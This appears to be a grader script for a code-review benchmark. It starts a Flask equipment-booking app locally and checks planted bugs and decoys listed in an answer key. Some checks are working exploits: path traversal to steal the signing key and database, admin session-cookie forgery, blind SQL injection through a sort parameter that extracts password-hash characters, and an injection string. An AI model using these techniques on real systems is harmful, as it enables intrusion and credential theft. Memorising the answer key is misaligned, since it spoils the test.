#!/usr/bin/env python3
"""answers.json의 문제와 정상인 곳을 실제로 띄운 앱에서 하나씩 확인한다.

app/requirements-dev.txt를 설치한 Python으로 실행한다. 앱은 임시 폴더에 복사해 띄우고 끝나면 지운다.
"""

import argparse
import csv
import importlib
import io
import json
import os
import re
import shutil
import signal
import socket
import sqlite3
import subprocess
import sys
import tempfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from contextlib import closing
from datetime import date, timedelta
from http.cookiejar import CookieJar
from itertools import pairwise
from pathlib import Path

HERE = Path(__file__).resolve().parent
JSON = {"Content-Type": "application/json"}
sys.dont_write_bytecode = True


def day(offset):
    return (date.today() + timedelta(days=offset)).isoformat()


class Client:
    def __init__(self, base, username=None):
        self.base = base
        self.jar = CookieJar()
        self.opener = urllib.request.build_opener(
            urllib.request.ProxyHandler({}), urllib.request.HTTPCookieProcessor(self.jar)
        )
        if username:
            status, _ = self.json("POST", "/api/login", {"username": username, "password": f"{username}-demo"})
            assert status == 200, f"{username} 로그인 실패: {status}"

    def raw(self, method, path, data=None, headers=None):
        request = urllib.request.Request(self.base + path, data=data, headers=headers or {}, method=method)
        try:
            with self.opener.open(request, timeout=120) as response:
                return response.status, response.read()
        except urllib.error.HTTPError as error:
            with error:
                return error.code, error.read()

    def page(self, path):
        status, body = self.raw("GET", path)
        return status, body.decode()

    def json(self, method, path, payload=None):
        data = None if payload is None else json.dumps(payload).encode()
        status, body = self.raw(method, path, data, JSON)
        return status, json.loads(body)

    def form(self, page, action, fields=(), file=None):
        """page를 열어 위조 방지 값을 얻고 action으로 폼을 보낸다."""
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(page)[1])[1]
        boundary = "----equipbook-check"
        parts = [(f'name="{name}"', value.encode()) for name, value in [("csrf_token", token), *dict(fields).items()]]
        if file:
            parts.append((f'name="file"; filename="{file[0]}"', file[1]))
        body = b"".join(
            f"--{boundary}\r\nContent-Disposition: form-data; {head}\r\n\r\n".encode() + value + b"\r\n"
            for head, value in parts
        )
        headers = {"Content-Type": f"multipart/form-data; boundary={boundary}"}
        status, content = self.raw("POST", action, body + f"--{boundary}--\r\n".encode(), headers)
        return status, content.decode()


class Site:
    """데이터 폴더 하나와 그 위에서 도는 서버."""

    def __init__(self, source, data_dir):
        self.source = source
        self.data_dir = data_dir
        self.database = data_dir / "equipbook.db"
        self.process = None
        with closing(socket.socket()) as probe:
            probe.bind(("127.0.0.1", 0))
            self.port = probe.getsockname()[1]
        self.base = f"http://127.0.0.1:{self.port}"
        self.command("init-db")
        self.command("seed-demo")
        self.start()

    def _environment(self):
        environment = {key: value for key, value in os.environ.items() if key != "SECRET_KEY"}
        environment.update(
            DATA_DIR=str(self.data_dir),
            HOST="127.0.0.1",
            PORT=str(self.port),
            JOB_INTERVAL_SECONDS="3600",
            PYTHONDONTWRITEBYTECODE="1",
            PYTHONIOENCODING="utf-8",
        )
        return environment

    def command(self, *arguments):
        return subprocess.run(
            [sys.executable, "-m", "equipbook", *arguments],
            cwd=self.source,
            env=self._environment(),
            capture_output=True,
            encoding="utf-8",
            check=False,
        )

    def start(self):
        self.process = subprocess.Popen(
            [sys.executable, "-m", "equipbook", "serve"],
            cwd=self.source,
            env=self._environment(),
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        for _ in range(100):
            if self.process.poll() is not None:
                raise RuntimeError("서버가 바로 끝났다")
            try:
                if Client(self.base).raw("GET", "/api/health")[0] == 200:
                    return
            except OSError:
                time.sleep(0.1)
        raise RuntimeError("서버가 뜨지 않았다")

    def stop(self):
        if self.process and self.process.poll() is None:
            self.process.send_signal(signal.SIGTERM)
            try:
                self.process.wait(timeout=15)
            except subprocess.TimeoutExpired:
                self.process.kill()
                self.process.wait()

    def sql(self, statement, values=()):
        with closing(sqlite3.connect(self.database, timeout=10)) as db, db:
            return db.execute(statement, values).fetchall()

    def item(self, code, quantity=1, category="기타"):
        self.sql(
            "INSERT INTO items (code, name, category, quantity) VALUES (?, ?, ?, ?)",
            (code, f"확인용 {code}", category, quantity),
        )
        return self.sql("SELECT id FROM items WHERE code = ?", (code,))[0][0]


def book(client, item_id, start, end, quantity=1):
    payload = {"item_id": item_id, "start_date": day(start), "end_date": day(end), "quantity": quantity}
    return client.json("POST", "/api/bookings", payload)


def report_cell(page, code):
    """사용 현황 표에서 (예약 건수, 사용 일수)를 읽는다."""
    found = re.search(rf"<td>{code}</td><td>[^<]*</td><td>(\d+)</td><td>(\d+)</td>", page)
    return (int(found[1]), int(found[2])) if found else None


def set_cookie(client, name, value):
    client.jar.clear()
    client.opener.addheaders = [("Cookie", f"{name}={value}")]


# --- 문제 ---------------------------------------------------------------------------------------


def month_boundary(site):
    manager = Client(site.base, "manager")
    insert = (
        "INSERT INTO bookings (item_id, user_id, start_date, end_date, quantity, created_at) VALUES (?, 2, ?, ?, 1, '')"
    )
    site.sql(insert, (site.item("VA-001"), "2031-02-01", "2031-02-03"))
    site.sql(insert, (site.item("VA-002"), "2031-01-30", "2031-02-02"))
    january = manager.page("/admin/reports?month=2031-01")[1]
    february = manager.page("/admin/reports?month=2031-02")[1]
    next_month_only, across = report_cell(january, "VA-001"), report_cell(january, "VA-002")
    assert report_cell(february, "VA-001") == (1, 3)
    return next_month_only == (1, 1) and across == (1, 3), f"1월 현황: 2월 예약 {next_month_only}, 걸친 예약 {across}"


def change_own_period(site):
    member = Client(site.base, "member1")
    _, created = book(member, site.item("VB-001"), 5, 6)
    period = {"start_date": day(5), "end_date": day(7)}
    status, body = member.json("PATCH", f"/api/bookings/{created['id']}", period)
    moved = {"start_date": day(20), "end_date": day(21)}
    assert member.json("PATCH", f"/api/bookings/{created['id']}", moved)[0] == 200
    return status == 409, f"하루 늘리기 {status} {body.get('error')}"


def double_booking(site):
    clients = [Client(site.base, name) for name in ("member1", "member2") * 4]
    for attempt in range(1, 41):
        item_id = site.item(f"VC-{attempt:03d}")
        barrier = threading.Barrier(len(clients))

        def request(client, target=item_id, gate=barrier):
            gate.wait()
            book(client, target, 5, 6)

        threads = [threading.Thread(target=request, args=(client,)) for client in clients]
        for thread in threads:
            thread.start()
        for thread in threads:
            thread.join()
        booked = site.sql("SELECT COALESCE(SUM(quantity), 0) FROM bookings WHERE item_id = ?", (item_id,))[0][0]
        if booked > 1:
            return True, f"{attempt}번째 시도: 1개뿐인 장비에 같은 기간 예약 {booked}건"
    return False, "40번 모두 한 건만 예약됨"


def own_export_refused(site):
    manager = Client(site.base, "manager")
    exported = manager.raw("GET", "/items.csv")[1]
    page = manager.form("/items", "/items/import", file=("items.csv", exported))[1]
    plain = manager.form("/items", "/items/import", file=("items.csv", exported.removeprefix(b"\xef\xbb\xbf")))[1]
    assert "건을 고쳤습니다" in plain
    return "필요한 열이 없습니다: code" in page, "내려받은 장비 CSV를 그대로 올리면 code 열이 없다고 거절"


def cancel_while_out(site):
    member, manager = Client(site.base, "member1"), Client(site.base, "manager")
    item_id = site.item("VE-001")
    booking = book(member, item_id, 0, 2)[1]["id"]
    assert manager.json("POST", f"/api/bookings/{booking}/checkout", {})[0] == 200
    page = member.form("/", f"/bookings/{booking}/cancel")[1]
    assert "대여 전 예약만 취소할 수 있습니다" in page
    status, body = member.json("POST", f"/api/bookings/{booking}/cancel", {})
    free = member.json("GET", f"/api/items/{item_id}/availability?from={day(0)}&to={day(0)}")[1]["min_free"]
    shown = status == 200 and body["status"] == "cancelled" and free == 1
    return shown, f"대여 중 예약을 API로 취소 {status} {body.get('status')}, 남은 수량 {free}"


def silent_refusal(site):
    member = Client(site.base, "member1")
    status, body = book(member, site.item("VF-001"), 1, 1, quantity=2)
    script = member.page("/static/app.js")[1]
    submit = script[script.index('"/api/bookings"') :]
    read = re.search(r"\} else \{\s*showMessage\(body\.(\w+)\);", submit)[1]
    return status == 409 and body.get("error") and read not in body, f"응답 칸 {sorted(body)}, 화면이 읽는 칸 {read}"


def filter_lost_on_next_page(site):
    member = Client(site.base, "member1")
    category = urllib.parse.quote("촬영")
    first = member.page(f"/items?category={category}&sort=name")[1]
    link = re.search(r'<a href="([^"]+)">다음</a>', first)[1].replace("&amp;", "&")
    second = member.page(link)[1]
    others = re.findall(r"<td>(노트북|음향|공구|기타)</td>", second)
    kept = re.findall(r"<td>(\S+)</td>\s*<td>\S*</td>\s*<td>\d+</td>", member.page(f"{link}&category={category}")[1])
    assert set(kept) <= {"촬영"}
    return "category" not in link and bool(others), f"다음 쪽 주소 {link}, 다른 분류 {len(others)}건"


def slow_booking_list(site):
    manager = Client(site.base, "manager")

    def grow(count):
        with closing(sqlite3.connect(site.database)) as db, db:
            for number in range(count):
                start = date.today() - timedelta(days=number % 700 + 10)
                cursor = db.execute(
                    "INSERT INTO bookings (item_id, user_id, start_date, end_date, quantity, status, created_at)"
                    " VALUES (?, 2, ?, ?, 1, 'returned', '')",
                    (number % 26 + 1, start.isoformat(), (start + timedelta(days=2)).isoformat()),
                )
                db.executemany(
                    "INSERT INTO booking_events (booking_id, actor_id, action, created_at) VALUES (?, 1, ?, '')",
                    [(cursor.lastrowid, action) for action in ("create", "checkout", "return")],
                )

    def measure(path="/admin/bookings"):
        started = time.perf_counter()
        assert manager.raw("GET", path)[0] == 200
        return time.perf_counter() - started

    grow(1500)
    small = measure()
    grow(4500)
    large, others = measure(), max(measure("/"), measure("/items"), measure("/admin/reports"), measure("/items/1"))
    site.sql("CREATE INDEX check_events ON booking_events (booking_id)")
    indexed = measure()
    shown = large > small * 6 and large > indexed * 4 and others < 1
    detail = f"1,500건 {small:.2f}초, 6,000건 {large:.2f}초(인덱스를 만들면 {indexed:.2f}초), 다른 화면 {others:.2f}초"
    return shown, detail


def waitlist_lost_on_restart(site):
    owner, waiter = Client(site.base, "member1"), Client(site.base, "member2")
    first, second = site.item("VI-001"), site.item("VI-002")
    bookings = [book(owner, item_id, 8, 9)[1]["id"] for item_id in (first, second)]
    period = {"start_date": day(8), "end_date": day(9)}
    for item_id in (first, second):
        assert waiter.json("POST", f"/api/items/{item_id}/waitlist", period)[0] == 201
    owner.json("POST", f"/api/bookings/{bookings[0]}/cancel", {})
    before = waiter.page("/")[1]
    assert "확인용 VI-001: " in before and "빈자리가 생겼습니다" in before
    assert f"<li>확인용 VI-002: {day(8)}" in before
    site.stop()
    site.start()
    after = waiter.page("/")[1]
    owner.json("POST", f"/api/bookings/{bookings[1]}/cancel", {})
    told = site.sql("SELECT COUNT(*) FROM notices WHERE body LIKE '%VI-002%'")[0][0]
    return "VI-002" not in after and told == 0, f"다시 시작한 뒤 신청 목록에서 사라지고, 취소해도 알림 {told}건"


def other_booking_by_api(site):
    created = book(Client(site.base, "member1"), site.item("VJ-001"), 3, 4)[1]
    other = Client(site.base, "member2")
    status, body = other.json("GET", f"/api/bookings/{created['id']}")
    assert other.page(f"/bookings/{created['id']}")[0] == 404
    contact = body.get("user", {}).get("contact")
    return status == 200 and bool(contact), f"다른 회원의 예약 {status}, 연락처 '{contact}' 노출(화면은 404)"


def manual_path_escape(site):
    from flask import Flask
    from flask.sessions import SecureCookieSessionInterface

    member = Client(site.base, "member1")
    status, body = member.raw("GET", "/manuals/..%2Fsecret_key")
    leaked = status == 200 and body == (site.data_dir / "secret_key").read_bytes()
    database = member.raw("GET", "/manuals/..%2Fequipbook.db")[1]
    if not leaked:
        return False, f"/manuals/..%2Fsecret_key {status}"
    forger = Flask("forger")
    forger.secret_key = body.decode()
    cookie = SecureCookieSessionInterface().get_signing_serializer(forger).dumps({"user_id": 1, "_permanent": True})
    forged = Client(site.base)
    set_cookie(forged, "session", cookie)
    admin = forged.page("/admin/bookings")[0]
    shown = database.startswith(b"SQLite format 3") and admin == 200
    return shown, f"서명 키와 DB를 내려받고, 그 키로 만든 쿠키로 관리자 화면 {admin}"


def sort_injection(site):
    member = Client(site.base, "member1")

    def order(sort):
        status, body = member.json("GET", "/api/items?category=%EA%B3%B5%EA%B5%AC&sort=" + urllib.parse.quote(sort))
        assert status == 200, status
        return [item["id"] for item in body["items"]]

    def holds(condition):
        return order(f"(CASE WHEN {condition} THEN id ELSE -id END)") == ascending

    ascending = order("id")
    actual = site.sql("SELECT password_hash FROM users WHERE id = 1")[0][0]
    letters = [chr(code) for code in range(33, 127) if chr(code) != "'"]
    position, guessed = actual.index("$") + 1, ""
    for offset in range(3):
        for letter in letters:
            if holds(f"(SELECT substr(password_hash, {position + offset + 1}, 1) FROM users WHERE id = 1) = '{letter}'"):
                guessed += letter
                break
    expected = actual[position : position + 3]
    return guessed == expected, "정렬 순서만 보고 관리자 비밀번호 해시의 글자 3개를 알아냄"


def no_backup(site):
    result = site.command("run-jobs")
    assert result.returncode == 0
    names = sorted(path.name for path in site.data_dir.iterdir())
    source = "".join(path.read_text(encoding="utf-8") for path in (site.source / "equipbook").glob("*.py"))
    missing = "backups" not in names and "backup" not in source.lower()
    return missing, f"정기 작업 뒤 데이터 폴더: {', '.join(names)}"


def export_ignores_period(site):
    manager = Client(site.base, "manager")
    query = f"?status=returned&from={day(-14)}&to={day(-9)}"
    page = manager.page("/admin/bookings" + query)[1]
    link = re.search(r'<a href="([^"]+)">CSV 내려받기</a>', page)[1].replace("&amp;", "&")
    rows = list(csv.DictReader(io.StringIO(manager.raw("GET", link)[1].decode("utf-8-sig"))))
    listed = int(re.search(r"모두 (\d+)건", page)[1])
    assert "from=" in link and {row["status"] for row in rows} == {"반납"}
    return len(rows) > listed, f"화면 {listed}건, 같은 조건의 CSV {len(rows)}건"


def import_half_done(site):
    manager = Client(site.base, "manager")
    content = "code,name,category,quantity\nVO-001,하나,기타,1\nVO-002,둘,기타,1\nVO-003,셋,기타,없음\n"
    page = manager.form("/items", "/items/import", file=("items.csv", content.encode()))[1]
    saved = site.sql("SELECT COUNT(*) FROM items WHERE code LIKE 'VO-%'")[0][0]
    return "4번째 줄" in page and saved == 2, f"4번째 줄이 잘못된 파일을 거절하고도 앞의 {saved}건을 저장"


def repeated_overdue_notice(site):
    item = "녹음기: 반납 기한"
    count = "SELECT COUNT(*) FROM notices WHERE user_id = 2 AND body LIKE ? || '%'"
    counts = [site.sql(count, (item,))[0][0]]
    for _ in range(3):
        assert site.command("run-jobs").returncode == 0
        counts.append(site.sql(count, (item,))[0][0])
    return all(later == earlier + 1 for earlier, later in pairwise(counts)), f"정기 작업마다 알림 수 {counts}"


def desk_without_tests(site):
    tests = "".join(path.read_text(encoding="utf-8") for path in (site.source / "tests").glob("*.py"))
    mentioned = [word for word in ("/checkout", "/return", "check_out", "take_back") if word in tests]

    def suite(*broken):
        with tempfile.TemporaryDirectory() as folder:
            copy = Path(folder) / "app"
            shutil.copytree(site.source, copy)
            module = copy / "equipbook" / "bookings.py"
            text = module.read_text(encoding="utf-8")
            for name in broken:
                text, changed = re.subn(rf"(def {name}\([^)]*\):\n)", r"\1    raise RuntimeError\n", text)
                assert changed == 1
            module.write_text(text, encoding="utf-8")
            environment = {**os.environ, "PYTHONDONTWRITEBYTECODE": "1"}
            command = [sys.executable, "-m", "pytest", "-q", "-x", "-p", "no:cacheprovider"]
            return subprocess.run(command, cwd=copy, env=environment, capture_output=True, check=False).returncode

    assert suite("create") == 1
    passed = suite("check_out", "take_back") == 0
    return not mentioned and passed, "대여·반납 함수를 망가뜨려도 시험이 모두 통과"


def duplicated_period_rule(site):
    sys.path.insert(0, str(site.source))
    try:
        bookings, waitlist = (importlib.import_module(f"equipbook.{name}") for name in ("bookings", "waitlist"))
        errors = importlib.import_module("equipbook.errors")
    finally:
        sys.path.pop(0)

    def outcome(check, start, end, limit):
        try:
            check(start, end, limit)
        except errors.ValidationError as error:
            return error.message
        return None

    different = 0
    for start in range(-3, 6):
        for end in range(-3, 40):
            for limit in (1, 14, 30):
                period = (date.fromisoformat(day(start)), date.fromisoformat(day(end)), limit)
                one, two = (outcome(check, *period) for check in (bookings.validate_period, waitlist.check_period))
                if (one is None) != (two is None):
                    return False, f"판정이 다름: {period}"
                different += one != two
    return different > 0, f"두 곳의 판정은 늘 같고 안내 문구만 {different}번 다름"


# --- 문제처럼 보이지만 맞는 곳 --------------------------------------------------------------------


def booking_filter_is_bound(site):
    manager = Client(site.base, "manager")
    quoted = urllib.parse.quote("' OR 1=1 --")
    codes = [manager.page(f"/admin/bookings?{name}={quoted}")[0] for name in ("status", "from", "to")]
    codes.append(manager.json("GET", f"/api/bookings?status={quoted}")[0])
    return codes == [400] * 4, f"따옴표를 넣은 조건 {codes}"


def api_needs_json(site):
    client = Client(site.base, "member1")
    body = json.dumps({"item_id": 1, "start_date": day(40), "end_date": day(40)}).encode()
    forms = ("text/plain", "application/x-www-form-urlencoded", "multipart/form-data; boundary=x")
    codes = [client.raw("POST", "/api/bookings", body, {"Content-Type": kind})[0] for kind in forms]
    cookie = next(iter(client.jar))
    lax = cookie.get_nonstandard_attr("SameSite") == "Lax"
    return codes == [415] * 3 and lax, f"폼으로 보낼 수 있는 형식 {codes}, SameSite=Lax {lax}"


def unknown_user_takes_same_time(site):
    def average(username):
        started = time.perf_counter()
        for _ in range(5):
            status, body = Client(site.base).json("POST", "/api/login", {"username": username, "password": "wrong"})
            assert status == 401
        return time.perf_counter() - started, body["error"]

    (known, message), (unknown, other) = average("member2"), average("nobody")
    site.sql("UPDATE users SET failed_count = 0, locked_until = 0")
    return message == other and 0.4 < known / unknown < 2.5, f"있는 아이디 {known:.2f}초, 없는 아이디 {unknown:.2f}초"


def blank_secret_key_is_kept(site):
    member = Client(site.base, "member1")
    path = site.data_dir / "secret_key"
    before, mode = path.read_text(), path.stat().st_mode & 0o777
    site.stop()
    site.start()
    status, _ = member.json("GET", "/api/bookings")
    return status == 200 and path.read_text() == before and mode == 0o600, f"다시 시작한 뒤 같은 쿠키로 {status}"


def both_ends_are_used(site):
    member = Client(site.base, "member1")
    item_id = site.item("WE-001")
    codes = [book(member, item_id, start, end)[0] for start, end in ((10, 12), (12, 13), (13, 14))]
    return codes == [201, 409, 201], f"끝나는 날 시작하는 예약 {codes[1]}, 다음 날 시작하는 예약 {codes[2]}"


def quoted_cells_come_back(site):
    manager = Client(site.base, "manager")
    names = ["=SUM(1)", "+82", "-5도 보관함", "@표시", "'따옴표'", "''=두 번", "평범한 이름"]
    lines = io.StringIO()
    writer = csv.writer(lines)
    writer.writerow(["code", "name", "category", "quantity"])
    for number, name in enumerate(names, start=1):
        site.sql(
            "INSERT INTO items (code, name, category, quantity) VALUES (?, ?, '기타', 1)", (f"WF-{number:03d}", name)
        )
    exported = manager.raw("GET", "/items.csv")[1].decode("utf-8-sig")
    assert ",'=SUM(1)," in exported
    page = manager.form("/items", "/items/import", file=("items.csv", exported.encode()))[1]
    assert "건을 고쳤습니다" in page
    stored = [row[0] for row in site.sql("SELECT name FROM items WHERE code LIKE 'WF-%' ORDER BY code")]
    return stored == names, "내보내고 다시 가져와도 이름이 그대로"


def booking_survives_kill(site):
    member = Client(site.base, "member1")
    created = book(member, site.item("WG-001"), 5, 6)[1]
    site.process.kill()
    site.process.wait()
    site.start()
    status, body = member.json("GET", f"/api/bookings/{created['id']}")
    whole = site.sql("PRAGMA integrity_check")[0][0]
    return status == 200 and body == created and whole == "ok", f"예약 직후 강제로 끝내고 다시 시작: {status}, DB {whole}"


def demo_accounts_need_command(site):
    again = site.command("seed-demo")
    with tempfile.TemporaryDirectory() as folder:
        fresh = Site.__new__(Site)
        fresh.source, fresh.data_dir, fresh.port = site.source, Path(folder), site.port
        fresh.database = fresh.data_dir / "equipbook.db"
        fresh.command("init-db")
        users = fresh.sql("SELECT COUNT(*) FROM users")[0][0]
    return again.returncode == 1 and users == 0, f"다시 넣기 거절({again.returncode}), init-db만 하면 계정 {users}개"


def smaller_quantity_keeps_bookings(site):
    member, manager = Client(site.base, "member1"), Client(site.base, "manager")
    item_id = site.item("WI-001", quantity=5)
    booking = book(member, item_id, 5, 6, quantity=4)[1]["id"]
    content = "code,name,category,quantity\nWI-001,줄인 장비,기타,2\n"
    manager.form("/items", "/items/import", file=("items.csv", content.encode()))
    free = member.json("GET", f"/api/items/{item_id}/availability?from={day(5)}&to={day(5)}")[1]["min_free"]
    status = member.json("GET", f"/api/bookings/{booking}")[1]["status"]
    return free == 0 and status == "reserved", f"수량을 5에서 2로 줄인 뒤 남은 수량 {free}, 예약 {status}"


def overdue_item_is_still_out(site):
    item_id = site.item("WJ-001")
    site.sql(
        "INSERT INTO bookings (item_id, user_id, start_date, end_date, quantity, status, notified_on, created_at)"
        " VALUES (?, 3, ?, ?, 1, 'out', ?, '')",
        (item_id, day(-4), day(-2), day(0)),
    )
    member = Client(site.base, "member1")
    days = member.json("GET", f"/api/items/{item_id}/availability?from={day(0)}&to={day(1)}")[1]["days"]
    free = [entry["free"] for entry in days]
    return free == [0, 1], f"기한이 이틀 지난 장비의 오늘·내일 남은 수량 {free}"


CHECKS = {
    "P01": month_boundary,
    "P02": change_own_period,
    "P03": double_booking,
    "P04": own_export_refused,
    "P05": cancel_while_out,
    "P06": silent_refusal,
    "P07": filter_lost_on_next_page,
    "P08": slow_booking_list,
    "P09": waitlist_lost_on_restart,
    "P10": other_booking_by_api,
    "P11": manual_path_escape,
    "P12": sort_injection,
    "P13": no_backup,
    "P14": export_ignores_period,
    "P15": import_half_done,
    "P16": repeated_overdue_notice,
    "P17": desk_without_tests,
    "P18": duplicated_period_rule,
    "N01": booking_filter_is_bound,
    "N02": api_needs_json,
    "N03": unknown_user_takes_same_time,
    "N04": blank_secret_key_is_kept,
    "N05": both_ends_are_used,
    "N06": quoted_cells_come_back,
    "N07": booking_survives_kill,
    "N08": demo_accounts_need_command,
    "N09": smaller_quantity_keeps_bookings,
    "N10": overdue_item_is_still_out,
}
OWN_SITE = {"P08"}  # 많은 자료를 넣으므로 따로 띄운다.


def check(name, site):
    try:
        shown, detail = CHECKS[name](site)
    except Exception as error:
        shown, detail = False, f"확인하지 못함: {type(error).__name__}: {error}"
    print(f"{name} {'확인' if shown else '실패'} - {detail}", flush=True)
    return bool(shown)


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--app", type=Path, default=HERE.parent / "app")
    parser.add_argument("ids", nargs="*", help="확인할 id. 비우면 모두 확인한다.")
    options = parser.parse_args()
    listed = json.loads((HERE / "answers.json").read_text(encoding="utf-8"))
    ids = [entry["id"] for entry in [*listed["problems"], *listed["decoys"]]]
    if sorted(ids) != sorted(CHECKS):
        raise SystemExit("answers.json의 id와 확인 목록이 다르다")
    chosen = options.ids or ids
    failed = []
    with tempfile.TemporaryDirectory(prefix="equipbook-check-") as folder:
        root = Path(folder)
        source = root / "app"
        ignored = shutil.ignore_patterns(".venv", ".env", "data", "__pycache__", ".pytest_cache")
        shutil.copytree(options.app, source, ignore=ignored)
        sites = []
        try:
            shared = Site(source, root / "shared")
            sites.append(shared)
            for name in chosen:
                site = shared
                if name in OWN_SITE:
                    site = Site(source, root / name)
                    sites.append(site)
                if not check(name, site):
                    failed.append(name)
        finally:
            for site in sites:
                site.stop()
    print(f"확인 {len(chosen) - len(failed)}개, 실패 {len(failed)}개")
    return 1 if failed else 0


if __name__ == "__main__":
    raise SystemExit(main())
